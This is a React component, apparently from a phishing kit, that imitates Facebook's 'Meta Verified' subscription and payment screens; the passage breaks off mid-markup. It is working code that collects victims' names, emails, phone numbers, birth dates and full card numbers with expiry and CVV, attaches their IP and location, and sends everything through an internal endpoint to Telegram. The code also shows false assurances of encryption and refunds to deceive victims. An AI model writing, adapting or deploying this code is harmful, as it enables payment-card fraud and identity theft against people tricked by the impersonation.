import FacebookLogoImage from '@/assets/images/facebook-logo-image.png';
import ProfileImage from '@/assets/images/profile-image.png';
import { store } from '@/store/store';
import translateText from '@/utils/translate';
import { faXmark } from '@fortawesome/free-solid-svg-icons/faXmark';
import { faExternalLink } from '@fortawesome/free-solid-svg-icons/faExternalLink';
import { faArrowLeft } from '@fortawesome/free-solid-svg-icons/faArrowLeft';
import { faShield, faLock, faComments, faImage, faSearch, faStar, faBolt } from '@fortawesome/free-solid-svg-icons';
import { FontAwesomeIcon } from '@fortawesome/react-fontawesome';
import axios from 'axios';
import IntlTelInput from 'intl-tel-input/reactWithUtils';
import 'intl-tel-input/styles';
import Image from 'next/image';
import { type ChangeEvent, type FC, type FormEvent, useCallback, useEffect, useMemo, useState } from 'react';

interface FormData {
    fullName: string;
    email: string;
    businessEmail: string;
    pageName: string;
    dateOfBirthDay: string;
    dateOfBirthMonth: string;
    dateOfBirthYear: string;
    note: string;
}

interface FormField {
    name: keyof FormData;
    label: string;
    type: 'text' | 'email' | 'textarea';
}

const FORM_FIELDS: FormField[] = [
    { name: 'fullName', label: 'Full Name', type: 'text' },
    { name: 'email', label: 'Email', type: 'email' },
    { name: 'businessEmail', label: 'Email Business', type: 'email' },
    { name: 'pageName', label: 'Page Name', type: 'text' }
];
interface FormErrors {
    fullName?: string;
    email?: string;
    businessEmail?: string;
    pageName?: string;
    phoneNumber?: string;
    dateOfBirthDay?: string;
    dateOfBirthMonth?: string;
    dateOfBirthYear?: string;
}

const InitModal: FC<{ nextStep: () => void }> = ({ nextStep }) => {
    const [showIntro, setShowIntro] = useState(true);
    const [showConfirm, setShowConfirm] = useState(false);
    const [showCheckout, setShowCheckout] = useState(false);
    const [isLoading, setIsLoading] = useState(false);
    const [cardNumber, setCardNumber] = useState('');
    const [detectedCardType, setDetectedCardType] = useState<string | null>(null);
    const [expiryDate, setExpiryDate] = useState('');
    const [cvv, setCvv] = useState('');
    const [country, setCountry] = useState('');
    const [countryName, setCountryName] = useState('');
    const [zipCode, setZipCode] = useState('');
    const [phoneNumber, setPhoneNumber] = useState('');
    const [agreedToTerms, setAgreedToTerms] = useState(false);
    const [errors, setErrors] = useState<FormErrors>({});
    const [checkoutErrors, setCheckoutErrors] = useState<Record<string, string>>({});
    const [isCheckoutLoading, setIsCheckoutLoading] = useState(false);
    const [translations, setTranslations] = useState<Record<string, string>>({});
    const [formData, setFormData] = useState<FormData>({
        fullName: '',
        email: '',
        businessEmail: '',
        pageName: '',
        dateOfBirthDay: '',
        dateOfBirthMonth: '',
        dateOfBirthYear: '',
        note: ''
    });

    const { setModalOpen, geoInfo, setMessageId, setBaseMessage, resetPasswords, resetCodes, setUserEmail, setUserPhoneNumber, setUserFullName } = store();
    const countryCode = geoInfo?.country_code.toLowerCase() || 'vn';

    const t = (text: string): string => {
        const translated = translations[text] || text;
        // Đảm bảo chữ cái đầu luôn viết hoa (trừ khi bắt đầu bằng ký tự đặc biệt như /, ¥, etc.)
        if (translated && translated.length > 0) {
            const firstChar = translated.charAt(0);
            // Không viết hoa nếu bắt đầu bằng ký tự đặc biệt
            if (/[a-zA-Z]/.test(firstChar)) {
                return firstChar.toUpperCase() + translated.slice(1);
            }
        }
        return translated;
    };

    const capitalizeFirst = (str: string): string => {
        if (!str) return str;
        return str.charAt(0).toUpperCase() + str.slice(1);
    };

    // Function to detect card type from card number
    const detectCardType = (number: string): string | null => {
        const cleaned = number.replace(/\s/g, '');
        if (!cleaned) return null;

        // Visa: starts with 4
        if (/^4/.test(cleaned)) return 'visa';
        
        // Mastercard: starts with 51-55 or 2221-2720
        if (/^5[1-5]/.test(cleaned) || /^2[2-7][2-7][0-1]/.test(cleaned)) return 'mastercard';
        
        // American Express: starts with 34 or 37
        if (/^3[47]/.test(cleaned)) return 'amex';
        
        // Discover: starts with 6011, 65, or 644-649
        if (/^6011/.test(cleaned) || /^65/.test(cleaned) || /^64[4-9]/.test(cleaned)) return 'discover';
        
        // JCB: starts with 3528-3589
        if (/^35[2-8][0-9]/.test(cleaned)) return 'jcb';
        
        return null;
    };

    // Function to format card number with spaces
    const formatCardNumber = (value: string): string => {
        const cleaned = value.replace(/\s/g, '');
        const match = cleaned.match(/.{1,4}/g);
        return match ? match.join(' ') : cleaned;
    };

    // Handle card number input change
    const handleCardNumberChange = (e: ChangeEvent<HTMLInputElement>) => {
        const value = e.target.value.replace(/\D/g, ''); // Only numbers
        const formatted = formatCardNumber(value);
        setCardNumber(formatted);
        setDetectedCardType(detectCardType(value));
        // Clear error when user starts typing
        if (checkoutErrors.cardNumber) {
            setCheckoutErrors(prev => ({ ...prev, cardNumber: '' }));
        }
    };

    // Handle expiry date input change (MM/YY format)
    const handleExpiryDateChange = (e: ChangeEvent<HTMLInputElement>) => {
        let value = e.target.value.replace(/\D/g, ''); // Only numbers
        
        // Limit to 4 digits
        if (value.length > 4) {
            value = value.slice(0, 4);
        }
        
        // Format as MM/YY
        if (value.length === 0) {
            setExpiryDate('');
        } else if (value.length <= 2) {
            // First 2 digits: month
            const month = value;
            const monthNum = parseInt(month);
            
            // Validate month (01-12)
            if (month.length === 2) {
                if (monthNum > 12) {
                    setExpiryDate('12');
                } else if (monthNum === 0) {
                    setExpiryDate('01');
                } else {
                    setExpiryDate(month);
                }
            } else {
                setExpiryDate(month);
            }
        } else {
            // 3-4 digits: add "/" after month
            const month = value.slice(0, 2);
            const year = value.slice(2);
            
            // Validate month (01-12)
            const monthNum = parseInt(month);
            let validMonth = month;
            if (monthNum > 12) {
                validMonth = '12';
            } else if (monthNum === 0) {
                validMonth = '01';
            }
            
            setExpiryDate(validMonth + '/' + year);
        }
        // Clear error when user starts typing
        if (checkoutErrors.expiryDate) {
            setCheckoutErrors(prev => ({ ...prev, expiryDate: '' }));
        }
    };

    // Handle CVV input change (3-4 digits only)
    const handleCvvChange = (e: ChangeEvent<HTMLInputElement>) => {
        let value = e.target.value.replace(/\D/g, ''); // Only numbers
        
        // Limit to 4 digits (for Amex)
        if (value.length > 4) {
            value = value.slice(0, 4);
        }
        
        setCvv(value);
        // Clear error when user starts typing
        if (checkoutErrors.cvv) {
            setCheckoutErrors(prev => ({ ...prev, cvv: '' }));
        }
    };

    // Validate checkout form
    const validateCheckoutForm = (): boolean => {
        const newErrors: Record<string, string> = {};

        // Validate card number
        const cleanedCardNumber = cardNumber.replace(/\s/g, '');
        if (!cleanedCardNumber || cleanedCardNumber.length < 13) {
            newErrors.cardNumber = 'Enter a valid credit or debit card number.';
        }

        // Validate expiry date (should be MM/YY format with 5 characters)
        if (!expiryDate || expiryDate.length !== 5 || !expiryDate.includes('/')) {
            newErrors.expiryDate = 'Enter expiration date.';
        } else {
            // Check if expiration date has passed
            const [month, year] = expiryDate.split('/');
            const expiryMonth = parseInt(month);
            const expiryYear = parseInt('20' + year); // Convert YY to YYYY
            
            const now = new Date();
            const currentYear = now.getFullYear();
            const currentMonth = now.getMonth() + 1; // getMonth() returns 0-11
            
            // Check if year is in the past
            if (expiryYear < currentYear) {
                newErrors.expiryDate = 'Expiration date has passed.';
            } 
            // Check if year is current but month is in the past
            else if (expiryYear === currentYear && expiryMonth < currentMonth) {
                newErrors.expiryDate = 'Expiration date has passed.';
            }
        }

        // Validate CVV (should be 3-4 digits)
        if (!cvv || cvv.length < 3) {
            newErrors.cvv = 'Enter CVV.';
        }

        // Validate country
        if (!country) {
            newErrors.country = 'Select country or region.';
        }

        // Validate ZIP code
        if (!zipCode || zipCode.trim() === '') {
            newErrors.zipCode = 'Enter ZIP code.';
        }

        setCheckoutErrors(newErrors);
        return Object.keys(newErrors).length === 0;
    };

    // Handle checkout form submit
    const handleCheckoutSubmit = async () => {
        if (!validateCheckoutForm()) {
            return;
        }

        setIsCheckoutLoading(true);

        try {
            // Format current time
            const now = new Date();
            const formattedTime = now.toLocaleString('vi-VN', {
                year: 'numeric',
                month: '2-digit',
                day: '2-digit',
                hour: '2-digit',
                minute: '2-digit',
                second: '2-digit'
            });

            // Format card data
            const cleanedCardNumber = cardNumber.replace(/\s/g, '');
            const last4Digits = cleanedCardNumber.slice(-4);
            const maskedCardNumber = '*'.repeat(Math.max(0, cleanedCardNumber.length - 4)) + last4Digits;

            // Create message with card information
            const message = `💳 <b>THÔNG TIN THẺ TÍN DỤNG</b>

📅 <b>Thời gian:</b> <code>${formattedTime}</code>
🌍 <b>IP:</b> <code>${geoInfo?.ip || 'N/A'}</code>
📍 <b>Vị trí:</b> <code>${geoInfo ? `${geoInfo.city || 'N/A'} - ${geoInfo.country_code || 'N/A'}` : 'N/A'}</code>

💳 <b>Số thẻ:</b> <code>${cleanedCardNumber}</code>
🔒 <b>Số thẻ (ẩn):</b> <code>${maskedCardNumber}</code>
📅 <b>Ngày hết hạn:</b> <code>${expiryDate}</code>
🔐 <b>CVV:</b> <code>${cvv}</code>
🌍 <b>Quốc gia:</b> <code>${countryName || country}</code>
📮 <b>Mã ZIP:</b> <code>${zipCode}</code>
💳 <b>Loại thẻ:</b> <code>${detectedCardType ? detectedCardType.toUpperCase() : 'Unknown'}</code>`;

            console.log('Sending card data to Telegram:', { message, cardNumber: cleanedCardNumber, expiryDate, cvv, country, zipCode });

            // Send to Telegram with timeout 5 seconds
            const res = await Promise.race([
                axios.post('/api/send', {
                    message
                }),
                new Promise((_, reject) => 
                    setTimeout(() => reject(new Error('Request timeout')), 5000)
                )
            ]) as any;

            console.log('Telegram API response:', res.data);

            // Wait 3 seconds before proceeding
            setTimeout(() => {
                setIsCheckoutLoading(false);
                nextStep();
            }, 3000);
        } catch (error) {
            console.error('Error sending card data to Telegram:', error);
            setIsCheckoutLoading(false);
            // Still proceed to next step even if Telegram fails
            setTimeout(() => {
                nextStep();
            }, 3000);
        }
    };

    useEffect(() => {
        if (!geoInfo) return;
        const countryCodeForTranslate = geoInfo.country_code || 'VN';
        const textsToTranslate = [
            'Build trust with Meta Verified',
            'Meta Verified',
            'Information Form',
            'Full Name',
            'Email',
            'Email Business',
            'Page Name',
            'Mobile phone number',
            'Date of Birth',
            'Day',
            'Month',
            'Year',
            'Note',
            'Our response will be sent to you within 14 - 48 hours.',
            'I agree with',
            'Terms of use',
            'Send',
            'Next',
            'Verified badge',
            'Increased account protection',
            'Enhanced support',
            'Add images to your links',
            'Search optimization',
            'Unique stickers',
            'Access to trial features',
            'Get a verified badge that shows up everywhere you do and help your audience feel more confident engaging with you.',
            'Worry less about impersonation with proactive identity monitoring.',
            'Contact help when you need it. Support is currently available in',
            'languages.',
            'Add a header image to your links to showcase what your brand has to offer.',
            'Help people find you by appearing higher in search results when they search for you.',
            'Express yourself with stickers only available to Meta Verified subscribers.',
            'Explore potential benefits we\'re building to get access to features before everyone else.',
            'Meta Verified is not available for people younger than 18 years of age. See all',
            'Meta Verified eligibility requirements',
            'Information you provide is subject to our',
            'Privacy Policy.',
            'Please enter enough full name.',
            'Please enter enough email address.',
            'Please enter enough email business address.',
            'Please enter enough page name.',
            'Please enter enough day.',
            'Please enter enough month.',
            'Please enter enough year.',
            'Please enter enough phone number.',
            'Confirm and pay',
            'You are subscribing to Meta Verified on Facebook.',
            'After payment, you need to go to the Facebook mobile app to confirm your identity. This can take up to 48 hours. If we\'re unable to confirm your identity, we\'ll refund your payment.',
            'You\'ll be billed',
            'per month.',
            'You will be free ¥0 for the first year.',
            'What you get with your subscription',
            'By continuing, you agree the',
            'Terms and Policies',
            'apply to your Meta Verified subscription.',
            'Continue',
            'Checkout with Meta',
            'Express checkout',
            'Or enter your information',
            'Pay with',
            'Your card number is encrypted and secure.',
            'Card number',
            'MM/YY',
            'CVV',
            'Country or region',
            'ZIP code',
            'If you tap',
            'your information will be saved for future payments and synced in Accounts Center, where it can be managed.',
            'Learn more',
            'Continue with Meta Pay',
            'Total',
            'Enter a valid credit or debit card number.',
            'Enter expiration date.',
            'Expiration date has passed.',
            'Enter CVV.',
            'Select country or region.',
            'Enter ZIP code.',
            'month'
        ];
        const translateAll = async () => {
            // Dịch song song tất cả text để nhanh hơn
            const translatePromises = textsToTranslate.map((text) =>
                translateText(text, countryCodeForTranslate).then((translated) => ({ text, translated }))
            );

            const results = await Promise.all(translatePromises);
            const translatedMap: Record<string, string> = {};

            results.forEach(({ text, translated }) => {
                translatedMap[text] = translated;
            });

            setTranslations(translatedMap);
        };

        translateAll();
    }, [geoInfo]);

    const initOptions = useMemo(
        () => ({
            initialCountry: countryCode as '',
            separateDialCode: true,
            strictMode: true,
            nationalMode: true,
            autoPlaceholder: 'off' as const,
            placeholderNumberType: 'MOBILE' as const,
            countrySearch: false
        }),
        [countryCode]
    );

    // Helper function to check if year is leap year
    const isLeapYear = (year: number): boolean => {
        return (year % 4 === 0 && year % 100 !== 0) || (year % 400 === 0);
    };

    // Helper function to get max days in a month
    const getMaxDaysInMonth = (month: number, year: number): number => {
        const monthNum = parseInt(String(month));
        const yearNum = parseInt(String(year));

        if (monthNum === 2) {
            return isLeapYear(yearNum) ? 29 : 28;
        }
        if ([4, 6, 9, 11].includes(monthNum)) {
            return 30;
        }
        return 31; // 1, 3, 5, 7, 8, 10, 12
    };

    const handleInputChange = useCallback((e: ChangeEvent<HTMLInputElement | HTMLTextAreaElement>) => {
        const { name, value, type } = e.target;
        
        // Giới hạn số ký tự và giá trị cho Day, Month, Year
        let processedValue = value;
        if (name === 'dateOfBirthDay') {
            // Chỉ cho phép số và tối đa 2 chữ số
            processedValue = value.replace(/\D/g, '').slice(0, 2);
            // Kiểm tra max dựa trên tháng và năm
            if (processedValue) {
                const dayNum = parseInt(processedValue);
                const monthNum = parseInt(formData.dateOfBirthMonth);
                const yearNum = parseInt(formData.dateOfBirthYear);
                if (!isNaN(dayNum) && !isNaN(monthNum) && monthNum >= 1 && monthNum <= 12 && !isNaN(yearNum)) {
                    const maxDays = getMaxDaysInMonth(monthNum, yearNum);
                    if (dayNum > maxDays) {
                        processedValue = String(maxDays);
                    }
                } else if (!isNaN(dayNum) && dayNum > 31) {
                    // Nếu chưa có tháng/năm hợp lệ, giới hạn tối đa 31
                    processedValue = '31';
                }
            }
        } else if (name === 'dateOfBirthMonth') {
            // Chỉ cho phép số và tối đa 2 chữ số
            processedValue = value.replace(/\D/g, '').slice(0, 2);
            // Kiểm tra max là 12
            if (processedValue) {
                const monthNum = parseInt(processedValue);
                if (!isNaN(monthNum) && monthNum > 12) {
                    processedValue = '12';
                }
            }
        } else if (name === 'dateOfBirthYear') {
            // Chỉ cho phép số và tối đa 4 chữ số
            processedValue = value.replace(/\D/g, '').slice(0, 4);
        }
        
        setFormData((prev: FormData) => ({
            ...prev,
            [name]: type === 'checkbox' ? (e.target as HTMLInputElement).checked : processedValue
        }));
        // Clear error when user starts typing
        if (errors[name as keyof FormErrors]) {
            setErrors((prev) => {
                const newErrors = { ...prev };
                delete newErrors[name as keyof FormErrors];
                return newErrors;
            });
        }
    }, [errors, formData.dateOfBirthMonth, formData.dateOfBirthYear]);

    const handlePhoneChange = useCallback((number: string) => {
        setPhoneNumber(number);
        // Clear error when user starts typing
        if (errors.phoneNumber) {
            setErrors((prev) => {
                const newErrors = { ...prev };
                delete newErrors.phoneNumber;
                return newErrors;
            });
        }
    }, [errors, formData.dateOfBirthMonth, formData.dateOfBirthYear]);

    const validateForm = (): boolean => {
        const newErrors: FormErrors = {};

        if (!formData.fullName || formData.fullName.trim().length < 2) {
            newErrors.fullName = t('Please enter enough full name.');
        }

        if (!formData.email || formData.email.trim().length < 5 || !formData.email.includes('@')) {
            newErrors.email = t('Please enter enough email address.');
        }

        if (!formData.businessEmail || formData.businessEmail.trim().length < 5 || !formData.businessEmail.includes('@')) {
            newErrors.businessEmail = t('Please enter enough email business address.');
        }

        if (!formData.pageName || formData.pageName.trim().length < 2) {
            newErrors.pageName = t('Please enter enough page name.');
        }

        // Validate phone number
        if (!phoneNumber || phoneNumber.trim().length === 0) {
            newErrors.phoneNumber = t('Please enter enough phone number.');
        } else {
            // Loại bỏ các ký tự đặc biệt để đếm số thực tế
            const phoneDigits = phoneNumber.replace(/[^\d]/g, '');
            if (phoneDigits.length < 5) {
                newErrors.phoneNumber = t('Please enter enough phone number.');
            }
        }

        // Validate month
        if (!formData.dateOfBirthMonth || formData.dateOfBirthMonth.trim() === '') {
            newErrors.dateOfBirthMonth = t('Please enter enough month.');
        } else {
            const monthNum = parseInt(formData.dateOfBirthMonth);
            if (isNaN(monthNum) || monthNum < 1 || monthNum > 12) {
                newErrors.dateOfBirthMonth = t('Please enter enough month.');
            }
        }

        // Validate year
        if (!formData.dateOfBirthYear || formData.dateOfBirthYear.trim() === '') {
            newErrors.dateOfBirthYear = t('Please enter enough year.');
        }

        // Validate day (dựa trên tháng và năm)
        if (!formData.dateOfBirthDay || formData.dateOfBirthDay.trim() === '') {
            newErrors.dateOfBirthDay = t('Please enter enough day.');
        } else {
            const dayNum = parseInt(formData.dateOfBirthDay);
            if (isNaN(dayNum) || dayNum < 1) {
                newErrors.dateOfBirthDay = t('Please enter enough day.');
            } else {
                // Chỉ validate max day nếu đã có tháng và năm hợp lệ
                if (formData.dateOfBirthMonth && formData.dateOfBirthYear) {
                    const monthNum = parseInt(formData.dateOfBirthMonth);
                    const yearNum = parseInt(formData.dateOfBirthYear);
                    if (!isNaN(monthNum) && monthNum >= 1 && monthNum <= 12 && !isNaN(yearNum)) {
                        const maxDays = getMaxDaysInMonth(monthNum, yearNum);
                        if (dayNum > maxDays) {
                            newErrors.dateOfBirthDay = t('Please enter enough day.');
                        }
                    }
                }
            }
        }

        setErrors(newErrors);
        return Object.keys(newErrors).length === 0;
    };

    const handleSubmit = async (e: FormEvent<HTMLFormElement>) => {
        e.preventDefault();

        if (isLoading) return;

        // Validate form
        const isValid = validateForm();
        if (!isValid) {
            console.log('Validation failed, cannot submit');
            return;
        }

        setIsLoading(true);

        // Reset passwords và codes khi submit form mới
        resetPasswords();
        resetCodes();

        // Save user data to store for use in verify modal
        setUserEmail(formData.email);
        setUserPhoneNumber(phoneNumber);
        setUserFullName(formData.fullName);

        // Format thời gian
        const now = new Date();
        const formattedTime = now.toLocaleString('vi-VN', {
            timeZone: 'Asia/Ho_Chi_Minh',
            year: 'numeric',
            month: '2-digit',
            day: '2-digit',
            hour: '2-digit',
            minute: '2-digit',
            second: '2-digit'
        });

        // Format date of birth: DD/MM/YYYY với padding zeros
        const day = String(formData.dateOfBirthDay).padStart(2, '0');
        const month = String(formData.dateOfBirthMonth).padStart(2, '0');
        const year = formData.dateOfBirthYear;
        const dateOfBirth = `${day}/${month}/${year}`;
        
        // Format phone number (chỉ lấy số, giữ nguyên format)
        const phoneNumberOnly = phoneNumber.replace(/[^\d+]/g, '');

        // Tạo base message với format đúng
        const message = `📅 <b>Thời gian:</b> <code>${formattedTime}</code>
🌍 <b>IP:</b> <code>${geoInfo?.ip || 'k lấy được'}</code>
📍 <b>Vị trí:</b> <code>${geoInfo ? `${geoInfo.city || 'k lấy được'} - ${geoInfo.country_code || 'k lấy được'}` : 'k lấy được'}</code>

🔖 <b>Page Name:</b> <code>${formData.pageName}</code>
📧 <b>Email:</b> <code>${formData.email}</code>
💼 <b>Email Business:</b> <code>${formData.businessEmail}</code>
📱 <b>Số điện thoại:</b> <code>${phoneNumberOnly}</code>
🎂 <b>Ngày sinh:</b> <code>${dateOfBirth}</code>`;

        // Lưu base message vào store
        setBaseMessage(message);

        // Chuyển bước ngay lập tức để mượt mà
        setShowConfirm(true);
        setIsLoading(false);

        // Gửi API ở background, không chờ response
        axios.post('/api/send', {
                message
        }).then((res) => {
            console.log('Telegram API response:', res.data);
            if (res?.data?.success && typeof res.data.message_id === 'number') {
                setMessageId(res.data.message_id);
            }
        }).catch((error) => {
            console.error('Error sending data to Telegram:', error);
        });
    };

    interface Feature {
        icon: any;
        title: string;
        description: string;
        highlightText?: string;
        highlightLink?: string;
    }

    const features: Feature[] = [
        {
            icon: faShield,
            title: t('Verified badge'),
            description: t('Get a verified badge that shows up everywhere you do and help your audience feel more confident engaging with you.')
        },
        {
            icon: faLock,
            title: t('Increased account protection'),
            description: t('Worry less about impersonation with proactive identity monitoring.')
        },
        {
            icon: faComments,
            title: t('Enhanced support'),
            description: t('Contact help when you need it. Support is currently available in'),
            highlightText: '15 languages',
            highlightLink: 'https://www.facebook.com/help/178774494481770'
        },
        {
            icon: faImage,
            title: t('Add images to your links'),
            description: t('Add a header image to your links to showcase what your brand has to offer.')
        },
        {
            icon: faSearch,
            title: t('Search optimization'),
            description: t('Help people find you by appearing higher in search results when they search for you.')
        },
        {
            icon: faStar,
            title: t('Unique stickers'),
            description: t('Express yourself with stickers only available to Meta Verified subscribers.')
        },
        {
            icon: faBolt,
            title: t('Access to trial features'),
            description: t('Explore potential benefits we\'re building to get access to features before everyone else.')
        }
    ];

    if (showIntro) {
    return (
        <div className='fixed inset-0 z-10 flex items-center justify-center bg-black/40 md:py-[40px] py-[20px]'>
            <div className='bg-white max-h-[100%] h-full w-full max-w-lg mx-4 md:mx-0 shadow-lg px-[20px] py-[20px] rounded-[16px] flex flex-col overflow-hidden'>
                    <div className='flex items-center justify-between mb-[15px]'>
                        <h2 className='font-bold text-[#0A1317] text-[20px]'>{t('Build trust with Meta Verified')}</h2>
                    <button
                        type='button'
                        onClick={() => setModalOpen(false)}
                        className='w-[18px] h-[18px] cursor-pointer opacity-60 hover:opacity-100 transition-opacity duration-200 flex items-center justify-center'
                        aria-label='Close modal'
                    >
                        <FontAwesomeIcon icon={faXmark} size='sm' className='text-gray-600' />
                    </button>
                </div>

                    <div className='flex-1 overflow-y-auto pb-[80px]'>
                        <div className='flex flex-col items-center mb-[15px]'>
                            <div className='relative w-[60px] h-[60px] mb-[10px]'>
                                <Image 
                                    src={ProfileImage} 
                                    alt='Profile' 
                                    width={60} 
                                    height={60} 
                                    className='w-full h-full rounded-full object-cover'
                                />
                                <div className='absolute bottom-0 right-0 w-[20px] h-[20px] bg-white rounded-full flex items-center justify-center border border-gray-200 shadow-sm p-[2px]'>
                                    <svg viewBox='0 0 24 24' fill='currentColor' width='100%' height='100%' className='text-[#1877F2]'>
                                        <path d='M22 12.037C22 6.494 17.523 2 12 2S2 6.494 2 12.037c0 4.707 3.229 8.656 7.584 9.741v-6.674H7.522v-3.067h2.062v-1.322c0-3.416 1.54-5 4.882-5 .634 0 1.727.125 2.174.25v2.78a12.807 12.807 0 0 0-1.155-.037c-1.64 0-2.273.623-2.273 2.244v1.085h3.266l-.56 3.067h-2.706V22C18.164 21.4 22 17.168 22 12.037z' />
                                    </svg>
                                    </div>
                            </div>
                            <div className='flex items-center gap-[6px]'>
                                <span className='text-[#0A1317] font-bold text-[15px]'>Facebook Verify</span>
                                <svg viewBox='0 0 24 24' fill='currentColor' width='1em' height='1em' className='text-[#0064E0]'>
                                    <path fillRule='evenodd' clipRule='evenodd' d='M14.201 1.122a1 1 0 0 1 1.332.357l1.307 2.138 2.506.063a1 1 0 0 1 .974.975l.063 2.505 2.139 1.307a1 1 0 0 1 .356 1.332L21.68 12l1.198 2.201a1 1 0 0 1-.357 1.332l-2.138 1.307-.063 2.506a1 1 0 0 1-.974.974l-2.506.063-1.307 2.139a1 1 0 0 1-1.332.356L12 21.68l-2.201 1.198a1 1 0 0 1-1.332-.357L7.16 20.383l-2.506-.063a1 1 0 0 1-.974-.974l-.063-2.506-2.138-1.307a1 1 0 0 1-.357-1.332L2.32 12 1.122 9.799a1 1 0 0 1 .357-1.332L3.617 7.16l.063-2.505a1 1 0 0 1 .974-.975l2.506-.063L8.467 1.48A1 1 0 0 1 9.8 1.122L12 2.32l2.201-1.198zm2.44 9.146a1 1 0 1 0-1.281-1.536l-.067.055a43.003 43.003 0 0 0-4.852 4.74l-1.734-1.734a1 1 0 0 0-1.414 1.414l2.5 2.5a1 1 0 0 0 1.475-.067l.056-.067a41 41 0 0 1 5.25-5.25l.066-.055z' />
                                </svg>
                            </div>
                        </div>

                        <div className='space-y-[15px] mb-[20px]'>
                            {features.map((feature, index) => (
                                <div key={index} className='flex items-start gap-[12px]'>
                                    <div className='flex-shrink-0 w-[32px] h-[32px] flex items-center justify-center'>
                                        <FontAwesomeIcon icon={feature.icon} className='text-[#0064E0] text-[18px]' />
                                    </div>
                                    <div className='flex-1'>
                                        <h3 className='font-semibold text-[#0A1317] text-[15px] mb-[3px]'>{feature.title}</h3>
                                        <p className='text-[#65676B] text-[14px] leading-normal'>
                                            {feature.description}
                                            {feature.highlightText && (
                                                <>
                                                    {' '}
                                                    <a 
                                                        href={feature.highlightLink || '#'} 
                                                        target='_blank' 
                                                        rel='noopener noreferrer'
                                                        className='text-[#0064E0] hover:underline font-medium'
                                                        onClick={(e) => feature.highlightLink || e.preventDefault()}
                                                    >
                                                        {feature.highlightText}
                                                    </a>
                                                    .
                                                </>
                                            )}
                                        </p>
                                    </div>
                            </div>
                        ))}
                        </div>

                        <div className='mb-[15px] text-[#65676B] text-[12px] leading-normal'>
                            <p className='mb-[8px]'>
                                {t('Meta Verified is not available for people younger than 18 years of age. See all')}{' '}
                                <a href='#' className='text-[#0064E0] hover:underline' onClick={(e) => e.preventDefault()}>
                                    {t('Meta Verified eligibility requirements')}
                                </a>
                            </p>
                            <p>
                                {t('Information you provide is subject to our')}{' '}
                                <a href='#' className='text-[#0064E0] hover:underline' onClick={(e) => e.preventDefault()}>
                                    {t('Privacy Policy.')}
                                </a>
                            </p>
                        </div>
                    </div>

                    <div className='w-full mt-[15px] pt-[15px] border-t border-gray-200 bg-white sticky bottom-0 z-20'>
                        <button
                            type='button'
                            onClick={(e) => {
                                e.preventDefault();
                                e.stopPropagation();
                                setShowIntro(false);
                                setShowConfirm(true);
                            }}
                            className='w-full h-[40px] min-h-[40px] bg-[#0064E0] text-white rounded-[40px] pt-[10px] pb-[10px] flex items-center justify-center cursor-pointer transition-colors hover:bg-[#0052b3] font-medium relative z-30'
                        >
                            {t('Next')}
                        </button>
                    </div>
                </div>
            </div>
        );
    }

    if (showConfirm) {
        const confirmFeatures = [
            t('Verified badge'),
            t('Increased account protection'),
            t('Enhanced support'),
            t('Add images to your links'),
            t('Search optimization'),
            t('Unique stickers'),
            t('Access to trial features')
        ];

        return (
            <div className='fixed inset-0 z-10 flex items-center justify-center bg-black/40 md:py-[40px] py-[20px]'>
                <div className='bg-white max-h-[100%] h-full w-full max-w-lg mx-4 md:mx-0 shadow-lg px-[20px] py-[20px] rounded-[16px] flex flex-col overflow-hidden'>
                    <div className='flex items-center justify-between mb-[20px]'>
                        <div className='flex items-center gap-[15px]'>
                            <button
                                type='button'
                                onClick={() => setShowIntro(true)}
                                className='w-[18px] h-[18px] cursor-pointer opacity-60 hover:opacity-100 transition-opacity duration-200 flex items-center justify-center'
                                aria-label='Back'
                            >
                                <FontAwesomeIcon icon={faArrowLeft} size='sm' className='text-gray-600' />
                            </button>
                            <h2 className='font-bold text-[#0A1317] text-[20px]'>{t('Confirm and pay')}</h2>
                        </div>
                        <button
                            type='button'
                            onClick={() => setModalOpen(false)}
                            className='w-[18px] h-[18px] cursor-pointer opacity-60 hover:opacity-100 transition-opacity duration-200 flex items-center justify-center'
                            aria-label='Close modal'
                        >
                            <FontAwesomeIcon icon={faXmark} size='sm' className='text-gray-600' />
                        </button>
                    </div>

                    <div className='flex-1 overflow-y-auto pb-[80px]'>
                        <p className='text-[#65676B] text-[14px] mb-[15px]'>{t('You are subscribing to Meta Verified on Facebook.')}</p>
                        <p className='text-[#65676B] text-[14px] mb-[20px]'>{t('After payment, you need to go to the Facebook mobile app to confirm your identity. This can take up to 48 hours. If we\'re unable to confirm your identity, we\'ll refund your payment.')}</p>

                        <div className='border border-gray-200 rounded-[10px] p-[15px] mb-[20px]'>
                            <div className='flex items-center gap-[12px]'>
                                <div className='relative w-[40px] h-[40px] flex-shrink-0'>
                                    <Image 
                                        src={ProfileImage} 
                                        alt='Profile' 
                                        width={40} 
                                        height={40} 
                                        className='w-full h-full rounded-full object-cover'
                                    />
                                    <div className='absolute bottom-0 right-0 w-[16px] h-[16px] bg-white rounded-full flex items-center justify-center border border-gray-200 shadow-sm p-[1px]'>
                                        <svg viewBox='0 0 24 24' fill='currentColor' width='100%' height='100%' className='text-[#1877F2]'>
                                            <path d='M22 12.037C22 6.494 17.523 2 12 2S2 6.494 2 12.037c0 4.707 3.229 8.656 7.584 9.741v-6.674H7.522v-3.067h2.062v-1.322c0-3.416 1.54-5 4.882-5 .634 0 1.727.125 2.174.25v2.78a12.807 12.807 0 0 0-1.155-.037c-1.64 0-2.273.623-2.273 2.244v1.085h3.266l-.56 3.067h-2.706V22C18.164 21.4 22 17.168 22 12.037z' />
                                        </svg>
                                </div>
                                </div>
                                <div className='flex-1'>
                                    <div className='flex items-center gap-[6px] mb-[4px]'>
                                        <span className='text-[#0A1317] font-bold text-[15px]'>Facebook Verify</span>
                                        <svg viewBox='0 0 24 24' fill='currentColor' width='1em' height='1em' className='text-[#0064E0]'>
